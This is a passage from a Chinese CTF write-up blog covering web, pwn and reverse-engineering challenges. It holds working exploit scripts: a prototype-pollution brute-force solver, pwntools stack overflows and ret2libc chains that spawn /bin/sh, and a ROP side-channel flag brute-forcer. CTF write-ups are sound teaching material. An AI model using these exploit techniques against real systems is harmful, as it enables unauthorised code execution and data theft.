![最终拿到flag](./images/14.webp)

还有另一种利用思路，都能原型链污染了，直接污染，进search路由搜索flag也行啊

但是这个search有点反人类（反正是给bot用的），不能直接搜到，要盲注

这里贴上大佬的脚本（是的，其实这题是bi0sCTF 2024的题目<https://siunam321.github.io/ctf/bi0sCTF-2024/Web-Exploitation/required-notes/>，但是不想注了，最终用了rce的方式）

```python
#!/usr/bin/env python3
import requests
import argparse
from bs4 import BeautifulSoup
from re import search

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.FLAG_FORMAT_REGEX_PATTERN = r'(bi0sctf{.*})'
        self.CUSTOMISE_ROUTE = '/customise'
        self.CREATE_NOTE_ROUTE = '/create'
        self.SEARCH_NOTE_ID_ROUTE = '/search/'
        self.VIEW_NOTE_ROUTE = '/view/'
        self.PROTOBUF_SCHEMA_PAYLOAD = 'option(foobar).constructor.prototype._peername.address = \"127.0.0.1\";optional'

        self.FLAG_NOTE_ID_LENGTH = 16
        self.CHARACTER_SET = 'abcdefghijklmnopqrstuvwxyz0123456789'
        self.INCORRECT_CHARACTER_STATUS_CODE = 200
        self.CORRECT_CHARACTER_STATUS_CODE = 500
        self.CORRECT_FINAL_CHARACTER_MESSAGE = 'Note found'
        self.leakedFlagNoteId = str()

    def injectPayloadToProtoBufSchema(self):
        print('[*] Injecting the Prototype Pollution payload into the message type `Note`...')
        dataObject = {'data':[{'title':self.PROTOBUF_SCHEMA_PAYLOAD},{'author':'optional'}]}
        response = requests.post(f'{self.baseUrl}{self.CUSTOMISE_ROUTE}', json=dataObject)

        isInjected = True if response.status_code == 200 else False
        if not isInjected:
            print('[-] The Prototype Pollution payload didn\'t get injected into the message type `Note`')
            exit(0)

        print('[+] The Prototype Pollution payload has been injected into the message type `Note`!')

    def pollutePeernameAttributeAddress(self):
        print('[*] Polluting `_peername`\'s attribute `address` into "127.0.0.1"...')
        dataObject = {'title':'','content':''}
        response = requests.post(f'{self.baseUrl}{self.CREATE_NOTE_ROUTE}', json=dataObject)

        confirmPollutionResponseStatusCode = requests.get(f'{self.baseUrl}{self.SEARCH_NOTE_ID_ROUTE}').status_code
        isPolluted = True if confirmPollutionResponseStatusCode == 404 else False
        if not isPolluted:
            print('[-] `_peername`\'s attribute `address` didn\'t get polluted')
            exit(0)

        print('[+] `_peername`\'s attribute `address` has been polluted!')

    def bruteForceNoteIdViaErrorBasedOracle(self):
        print('[*] Brute forcing the flag\'s note ID...')
        leakedFlagNoteId = str()
        while len(leakedFlagNoteId) < self.FLAG_NOTE_ID_LENGTH:
            for character in self.CHARACTER_SET:
                print(f'[*] Brute forcing character "{character}" | Current leaked flag note ID: {leakedFlagNoteId}', end='\r')
                fullLeakedNoteId = leakedFlagNoteId + character
                response = requests.get(f'{self.baseUrl}{self.SEARCH_NOTE_ID_ROUTE}{fullLeakedNoteId}')

                isCorrectCharacter = True if response.status_code == self.CORRECT_CHARACTER_STATUS_CODE else False
                isIncorrectCharacter = True if response.status_code == self.INCORRECT_CHARACTER_STATUS_CODE else False

                if isIncorrectCharacter:
                    isCorrectFinalCharacter = True if response.json()['Message'] == self.CORRECT_FINAL_CHARACTER_MESSAGE else False
                    if isCorrectFinalCharacter:
                        leakedFlagNoteId += character
                        break

                if not isCorrectCharacter:
                    continue

                leakedFlagNoteId += character
                break

        if len(leakedFlagNoteId) != self.FLAG_NOTE_ID_LENGTH:
            print('\n[-] Couldn\'t brute force the flag\'s note ID')
            exit(0)

        self.leakedFlagNoteId = leakedFlagNoteId
        print(f'\n[+] The flag\'s note ID has been brute forced! Note ID: {self.leakedFlagNoteId}')

    def viewFlagNote(self):
        flagNoteId = self.leakedFlagNoteId
        response = requests.get(f'{self.baseUrl}{self.VIEW_NOTE_ROUTE}{flagNoteId}')
        soup = BeautifulSoup(response.text, 'html.parser')

        flagText = soup.find('p').text
        isMatchedFlag = search(self.FLAG_FORMAT_REGEX_PATTERN, flagText)
        if not isMatchedFlag:
            print('\n[-] Couldn\'t view the flag\'s note')
            exit(0)

        flag = isMatchedFlag.group(1)
        print(f'[+] The flag note has been viewed! Here\'s the flag: {flag}')

    def solve(self):
        self.injectPayloadToProtoBufSchema()
        self.pollutePeernameAttributeAddress()

        self.bruteForceNoteIdViaErrorBasedOracle()
        self.viewFlagNote()

def argumentParser():
    parser = argparse.ArgumentParser(description='A solve script for web challenge "required notes" at bi0sCTF 2024.')
    parser.add_argument('-b', '--baseurl', metavar='<Base URL>', help='The instance\'s base URL. For example: https://ch15340143281.ch.eng.run', required=True)

    return parser.parse_args()

if __name__ == '__main__':
    args = argumentParser()
    solver = Solver(args.baseurl)
    solver.solve()
```

后续：因为有人搜出来这个脚本，于是侧信道关掉了，这个脚本用不了，但是我的没用到侧信道，所以能直接打

# **pwn**

> 从零开始的pwn。。。最难的一个方向

## **babystack**

最基础的溢出

```python
from pwn import *

io = remote("nc1.ctfplus.cn",11093)
system_addr = 0x4006E6 #后门函数的位置

io.sendlineafter("Please input the length of your name", b"-1")     #输入-1，转换为size_t后变成4294967295
io.recvuntil("What's u name?")
payload = b'a' * (0x10 + 8) + p64(system_addr)#加8是覆盖旧的基址指针，然后加上返回地址
io.sendline(payload)
io.interactive()
```

## **dizzy**

差不多其实是逆向

```python
from pwn import *
context.log_level='debug'
p=remote('nc1.ctfplus.cn', 37472)
flag="PvvN| 1S S0 GREAT!;/bin/sh\x00\x00"
print(len(flag))
for i in range(7):
    a=i*4
    p.sendline(str(u32(flag[a:a+4])-99))
for i in range(13):
    p.sendline('1')

p.interactive()
```

## **baby_rop**

libc泄露

找pop rdi位置

```
(myenv) root@dkhkljCldvhMynf:~# ROPgadget --binary pwn |grep "pop rdi"
0x0000000000400733 : pop rdi ; ret
```

通过`puts`泄露出`read`地址

搜索相应的`libc`，然后计算基址和`system`，`/bin/sh`的地址

不过这里搜索有点怪，试了很多次才找到正确的`libc`

```python
from pwn import *
from LibcSearcher import *
context.log_level = 'debug'

io= remote("nc1.ctfplus.cn", 23027)
elf = ELF("pwn")
offest = 0x20
rdi_ret_addr = 0x400733
rsi_ret_addr = 0x400731
puts_plt = elf.plt['puts']
read_got = elf.got['read']
main_addr = elf.sym['main']
payload = b'a'*(offest+8)+p64(rdi_ret_addr)+p64(read_got)+p64(puts_plt)+p64(main_addr)
#将read_got放进rdi，然后读取，最后返回到main函数
io.recvuntil('Pull up your sword and tell me u story!')
io.sendline(payload)
io.recv()
read_addr=u64(io.recv(6).ljust(8,b'\0'))
libc=LibcSearcher('read',read_addr)
libc_base = read_addr-libc.dump('read')
system_addr = libc_base+libc.dump('system')
sh_addr = libc_base+libc.dump("str_bin_sh")
payload1= b'a'*(offest+8)+p64(rdi_ret_addr)+p64(sh_addr)+p64(system_addr)
#将计算好偏移量的/bin/sh存入rdi,然后system调用
io.sendline(payload1)
io.interactive()
```

![libcsearch截图](./images/15.webp)

## **encrypted_stack**

首先是给了个n和e，要求写20次密码题

直接分解即可，然后当成密码题去写

```
p=261571747
q=361571773
```

找pop rdi和ret

```
(myenv) root@dkhkljCldvhMynf:~# ROPgadget --binary encrypted_stack |grep "pop rdi"
0x0000000000400952 : pop rdi ; ret
```

```
(myenv) root@dkhkljCldvhMynf:~# ROPgadget --binary encrypted_stack |grep "ret"
0x00000000004006e1 : ret
```

`input you name`那个函数要打两次，第一次获取`puts`函数地址，第二次跳到`sh`

这里用这个网站找了一下偏移量，猜测跟上一题（`baby_rop`）用的`libc`是一样的

[libc database search](https://libc.blukat.me/?q=puts%3Aa5b6a0&l=libc6_2.23-0ubuntu11.3_amd64)

![查找libc网页](./images/16.webp)

```python
from pwn import *
import libnum
context.log_level="debug"
io=remote("nc1.ctfplus.cn", 27624)
elf=ELF("encrypted_stack")

n=94576960329497431
e=65537
p=261571747
q=361571773
phin=(p-1)*(q-1)
d=libnum.invmod(e,phin)

io.recvuntil("input key\n")
for i in range(20):
	c=int(io.recvuntil("\n")[:-1])
	m=pow(c,d,n)
	io.sendline(str(m))
	io.recvline()

puts_got=elf.got["puts"]
puts_plt=elf.plt["puts"]
vuln_addr=0x400B30
pop_rdi=0x400952
ret=0x4006e1

io.recvuntil("input you name:\n")
payload=b"a"*0x48+p64(pop_rdi)+p64(puts_got)+p64(puts_plt)+p64(vuln_addr)
#覆盖返回地址,用pop rdi来将puts_got存入rdi寄存器，然后puts_plt来返回puts的地址(相当于puts(puts@got)),最后返回到漏洞函数
io.sendline(payload)
puts_addr=u64(io.recvuntil(b"\x7f")[-6:].ljust(8,b"\0"))
print("puts_addr=="+hex(puts_addr))
libc_base = puts_addr - 0x6f6a0    # puts 偏移
system = libc_base + 0x453a0       # system 偏移
binsh = libc_base + 0x18ce57       # /bin/sh 偏移

io.recvuntil("input you name:\n")
payload=b"a"*0x48+p64(pop_rdi)+p64(binsh)+p64(ret)+p64(system)
#将/bin/sh地址存入rdi，用ret对齐（16字节）最后调用system
io.sendline(payload)

io.interactive()
```

不过这里其实不用对齐，因为系统版本太老了(乌班图16.04)，没有太多安全限制

## **cmp**

![梳理好的反编译程序](./images/17.webp)

![沙盒规则](./images/18.webp)

![各种保护](./images/19.webp)

 白名单允许`open`和`read`系统调用，开启`RELRO`，`PIE`

提示侧信道攻击，猜测是一个个字节去比对flag是否正确，通过程序退出状态来判断是否判断正确（web里也有类似的手法，就是盲注）

一开始想写`shellcode`，后面发现行不通，只能用`rop`链打

允许输入内容进`y`数组，而且读取的`flag`大小跟`y`数组相同，所以只要把猜测的`flag`放进`y`然后调用`strcmp`即可

不过`strcmp`返回的是函数指针，要用`j_strcmp`(去`libc`里面找),此时返回的就是0或1了

![从libc里找到j_strcmp函数地址](./images/20.webp)

如果相同就会把`rax`设置为`0`，巧的是此时调用`syscall`就是调用`read`

不过`read`还需其他参数，分别放进

- `rdi=0`：文件描述符（标准输入）
- `rsi`：缓冲区地址（`my_flag_addr+0x40`）
- `rdx=1`：读取的字节数

但是这里有个**坑**，这个`libc`没有纯净的`pop rdx; ret;`

只有个`pop rdx; pop r12; ret;`

所以要额外清理一下

调用`read`之后，程序不会直接退出，可以通过`p.recv(1, timeout=2)`判断是否退出

如果退出了会报错

但是这里也有一个**坑**，就是第一次`recv`会收到`\n`

第二次的才是`read`

```python
from pwn import *
import sys

context(os='linux', arch='amd64')
context.log_level = 'error'

libc = ELF("./libc.so.6")

def try_flag(flag):
    try:
        #p = process("./pwn")
        p = remote("nc1.ctfplus.cn", 32730)
        p.recvuntil(b"puts address:")
        puts_leak = int(p.recvline().strip(), 16)
        p.recvuntil(b"flag:")
        flag_addr = int(p.recvline().strip(), 16)
        p.recvuntil(b"y:")
        my_flag_addr = int(p.recvline().strip(), 16)
        log.info(f"libc_base: {hex(libc_base)}")
        log.info(f"flag_addr: {hex(flag_addr)}")
        log.info(f"my_flag_addr: {hex(my_flag_addr)}")

        # Gadgets
        libc_base = puts_leak - libc.sym['puts']
        pop_rdi = libc_base + 0x2a3e5       # pop rdi; ret;
        pop_rsi = libc_base + 0x2be51       # pop rsi; ret;
        pop_rdx_r12 = libc_base + 0x11f2e7  # pop rdx; pop r12; ret;
        j_strcmp = libc_base + 0x28690      # j_strcmp
        syscall= libc_base + 0x29db4		# syscall

        # 溢出
        payload = b'A' * 0x28
        # 比较
        payload += p64(pop_rdi)
        payload += p64(my_flag_addr)
        payload += p64(pop_rsi)
        payload += p64(flag_addr)
        payload += p64(j_strcmp)
        # read
        payload += p64(pop_rdi)
        payload += p64(0)                   # fd=0 (stdin)
        payload += p64(pop_rsi)
        payload += p64(my_flag_addr+0x40)   # Buffer
        payload += p64(pop_rdx_r12)
        payload += p64(1)                   # length=1
        payload += p64(0)                   # r12 (garbage)
        payload += p64(syscall)             # syscall

        p.sendafter(b"Guess", flag)
        p.sendline(payload)
        #p.interactive()
        try:
            if p.recv(1, timeout=2):
                p.recv(1, timeout=2)#坑
                p.close()
                return True
        except:
            p.close()
            return False
    except:
        return False

flag = "ynuctf{"
charset = "qazwsxedcrfvtgbyhnujmikolp1234567890{}-QAZWSXEDCRFVTGBYHNUJMIKOLP_!@#$%^&*()_+|~`"

while not flag.endswith('}'):
    for c in charset:
        current_guess = flag + c
        sys.stdout.write(f"\rTrying: {current_guess}")
        sys.stdout.flush()
        if try_flag(current_guess):
            flag = current_guess
            print(f"\nSuccess: {flag}")
            break
    else:
        print("\nFailed to find next character")
        break

print(f"Final flag: {flag}")
```

然后就看着flag一个个爆出来就行了

# **re**

> re0-从零开始的逆向，全靠ai辅助解题，感觉挺好玩的（防ak题除外）

## **ez_map**

![](./images/21.webp)

前面是读取输入，然后给main_validatePath函数

跟进去

![](./images/22.webp)

大概就是遇到#就失败，终点$算成功

找到map即可

![](./images/23.png)

然后照着走就行了

路径`WDDDWWAAAWAASAAWWW`

对了，源码里面泄露的`flag`是假的，真正的`flag`是

`ynuctf{WDDDWWAAAWAASAAWWW}`

## **ez_apk**

反编译一下

```java
package com.example.ez_apk;

import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

/* loaded from: classes3.dex */
public class MainActivity extends AppCompatActivity {
    private static final String SECRET_KEY = "ynuCTF_CloudEver";
    private static final String TARGET_ENCRYPTED = "RpCFpywZhFRfuAGBxz6wlY/sTELIEx9rUgMJbswe0gxSQtisQ9AyFUbSgbM9fxUN";

    @Override // androidx.fragment.app.FragmentActivity, androidx.activity.ComponentActivity, androidx.core.app.ComponentActivity, android.app.Activity
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        final EditText etInput = (EditText) findViewById(R.id.etInput);
        Button btnCheck = (Button) findViewById(R.id.btnCheck);
        final TextView tvResult = (TextView) findViewById(R.id.tvResult);
        btnCheck.setOnClickListener(new View.OnClickListener() { // from class: com.example.ez_apk.MainActivity$$ExternalSyntheticLambda0
            @Override // android.view.View.OnClickListener
            public final void onClick(View view) {
                MainActivity.this.m68lambda$onCreate$0$comexampleez_apkMainActivity(etInput, tvResult, view);
            }
        });
    }

    /* renamed from: lambda$onCreate$0$com-example-ez_apk-MainActivity, reason: not valid java name */
    /* synthetic */ void m68lambda$onCreate$0$comexampleez_apkMainActivity(EditText etInput, TextView tvResult, View v) {
        String input = etInput.getText().toString();
        if (input.isEmpty()) {
            Toast.makeText(this, "请输入内容", 0).show();
            return;
        }
        try {
            String encrypted = encrypt(input);
            if (encrypted.equals(TARGET_ENCRYPTED)) {
                tvResult.setText("验证成功 ✅");
            } else {
                tvResult.setText("验证失败 ❌\n加密结果：" + encrypted);
            }
        } catch (Exception e) {
            e.printStackTrace();
            tvResult.setText("加密出错：" + e.getMessage());
        }
    }

    private String encrypt(String strToEncrypt) throws Exception {
        SecretKeySpec secretKey = new SecretKeySpec(SECRET_KEY.getBytes(StandardCharsets.UTF_8), "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, secretKey);
        byte[] encryptedBytes = cipher.doFinal(strToEncrypt.getBytes(StandardCharsets.UTF_8));
        return Base64.getEncoder().encodeToString(encryptedBytes);
    }
}
```

AES直接就能解出flag

```python
from Crypto.Cipher import AES
import base64

encrypted_data = "RpCFpywZhFRfuAGBxz6wlY/sTELIEx9rUgMJbswe0gxSQtisQ9AyFUbSgbM9fxUN"
key = "ynuCTF_CloudEver".encode('utf-8')
assert len(key) == 16, "密钥长度错误"
cipher = AES.new(key, AES.MODE_ECB)
encrypted_bytes = base64.b64decode(encrypted_data)
decrypted_bytes = cipher.decrypt(encrypted_bytes)
pad_length = decrypted_bytes[-1]
plaintext = decrypted_bytes[:-pad_length]
print("解密后的Flag:", plaintext.decode('utf-8'))
```

## **ez_pyd**

![](./images/24.webp)

看到xor什么的，猜测逻辑大概就是读取key然后异或

那么只需要拿到key即可 但是直接静态分析是没有key的（有点难找，所以选择用xor小特性）

这里的pyd相当于动态链接库，安装python3.10，把脚本和pyd放到同一个文件就能导入

```python
from xor import encrypt

def guess_xor_key():
    test_cases = [
        ("\x00" * 32, "全零明文")
    ]
    for plain, desc in test_cases:
        try:
            encrypted = encrypt(plain)
            hex_result = encrypted.encode("latin-1").hex()
            print(f"测试用例: {desc}")
            print(f"加密结果 (hex): {hex_result}")
            print("=" * 50)
        except Exception as e:
            print(f"加密失败 ({desc}): {e}")

if __name__ == "__main__":
    guess_xor_key()
```

由于异或的特性，直接发送全0的数据，得到的就是key了

那么从输出的16进制中提取出key

`77656c63306d6532796e75637466`

然后异或即可拿到flag

完整脚本

```python
from xor import encrypt

zero_input = "\x00" * 32
encrypted_hex = encrypt(zero_input)
key_bytes = bytes.fromhex(encrypted_hex)

target_hex = "0e0b1900440b1e4511172a0d1b1228111e1a6f155540261c1015111404004d1e"
target_bytes = bytes.fromhex(target_hex)

decrypted = bytes([target_bytes[i] ^ key_bytes[i % len(key_bytes)] for i in range(len(target_bytes))])
print("flag:", decrypted.decode("utf-8", errors="replace"))
```

> 写的时候忘记了xor有个更好的特性，就是密文放进去再异或一边就是明文了。。。连key都不需要算

## **ez_jni**

打开apk

![](./images/25.webp)

发现对`ez_jni`库的调用

反编译这个库

![](./images/26.webp)

发现密钥是硬编码的，加密方式为`ARC4`

其中密文是`v15`

进去看到密文

![](./images/27.webp)

不过这里要注意小端序转换

最终脚本

```python
from Crypto.Cipher import ARC4

def try_decrypt(hardcoded_hex, combination_name):
    try:
        hardcoded_cipher = bytes.fromhex(hardcoded_hex.replace(" ", ""))
        cipher = ARC4.new(b"jni_CloudEver")
        keystream = cipher.encrypt(b"\x00" * len(hardcoded_cipher))
        plaintext = bytes([hc ^ ks for hc, ks in zip(hardcoded_cipher, keystream)])
        print(f"[{combination_name}]")
        print("Hex:", plaintext.hex())
        print("ASCII:", plaintext.decode(errors="ignore")[:40], "\n")
    except Exception as e:
        print(f"Error in {combination_name}: {e}")

try_decrypt(
    "8D851F15AB765E28581A4B0D5788E1E0"
    "4F0BB13A8B39005D81D9C772BD0B90C3"
    "69D64CB87CB32E00",
    "小端序"
)
```

## **ez_llvm**

main函数调用了一个奇奇怪怪的函数

![](./images/28.webp)

进去之后是一大坨

![](./images/29.webp)

![](./images/30.webp)

将所有内容给ai，最终梳理出来的逻辑大概是生成key然后异或，与目标进行比对

key似乎动态生成，不清楚具体是什么

但是已知前缀是`ynuctf{`所以可以进行已知明文攻击来找规律

通过尝试，最后发现其实某位的key实际上就是下一位的明文

那么就可以链式推导出flag了

```python
encrypted = [
    0x17, 0x1B, 0x16, 0x17, 0x12, 0x1D, 0x17, 0x5D,
    0x47, 0x1B, 0x32, 0x27, 0x48, 0x42, 0x2D, 0x2C,
    0x1B, 0x01, 0x0F, 0x12, 0x2B, 0x6E, 0x42, 0x2C,
    0x39, 0x13, 0x1B, 0x13, 0x28
]
known_plaintext = [0x79, 0x6E, 0x75, 0x63, 0x74, 0x66, 0x7B]
flag = known_plaintext.copy()

for i in range(len(known_plaintext) - 1, len(encrypted)-1):
    if i >= len(flag):
        break
    # 加密规则：encrypted[i] = flag[i] ^ flag[i+1]
    # 推导下一个字符：flag[i+1] = flag[i] ^ encrypted[i]
    next_char = flag[i] ^ encrypted[i]
    flag.append(next_char)
flag_str = ''.join([chr(c) for c in flag])
print("Flag:", flag_str)
```

# 最后

第一次从零开始学好多方向啊，感觉逆向和pwn其实还挺有趣的~~（虽然多半靠ai）~~

估计以后会稍微深入学一下

最后，欢迎各位师傅找我交流技术问题，邮箱`enoch@enoch.host`

博客也是刚建没多久，欢迎来看看，互换友链什么的

[wp](/categories/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

蓝桥杯2025 wp](/archives/lanqiaobei2025-wp)
[上一篇

HackTricks学习记录](/archives/hacktricks-study)
